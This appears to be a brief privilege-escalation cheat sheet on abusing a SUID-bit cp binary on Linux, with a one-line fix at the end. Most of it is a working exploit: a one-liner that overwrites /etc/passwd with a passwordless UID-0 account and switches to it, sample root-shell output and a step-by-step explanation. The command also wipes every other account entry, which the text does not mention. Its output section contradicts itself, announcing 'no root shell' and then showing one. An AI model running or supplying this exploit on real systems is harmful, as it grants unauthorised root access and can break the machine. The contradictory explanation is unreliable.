# SUID PrivEsc: cp

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep cp
```

Expected output:

```text
/bin/cp
```

# 2. Exploitation
the exploit/abuse command:

```bash
echo 'newroot::0:0:root:/root:/bin/bash' > /tmp/passwd && cp /tmp/passwd /etc/passwd && su newroot
```

command output:

NO ROOT SHELL HERE! THIS IS USED TO WRITE ROOT-ONLY FILES:

```bash
normalwww-datashell:/$ echo 'newroot::0:0:root:/root:/bin/bash' > /tmp/passwd && cp /tmp/passwd /etc/passwd && su newroot     <-- overwrite file
rootshell# whoami
root
rootshell#
```

# 3. Why it works
Breaking down the command chain: echo 'newroot::0:0:root:/root:/bin/bash' > /tmp/passwd && cp /tmp/passwd /etc/passwd && su newroot 

+ cp -> A tool that copys file contents to other/new files. runs as root since 's' bit in on

+ echo 'newroot... -> creates a new file in the /tmp dir that has 

+ cp /tmp/pas... -> overwrites the user/root password file with the /tmp fake file which holds the new root user details to be created once in /etc/passwd

+ su newroot -> now that the new user you created as root is in the system's user/root creds file you can easlly switch to that root level user with the creds you assigned

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /bin/cp
```
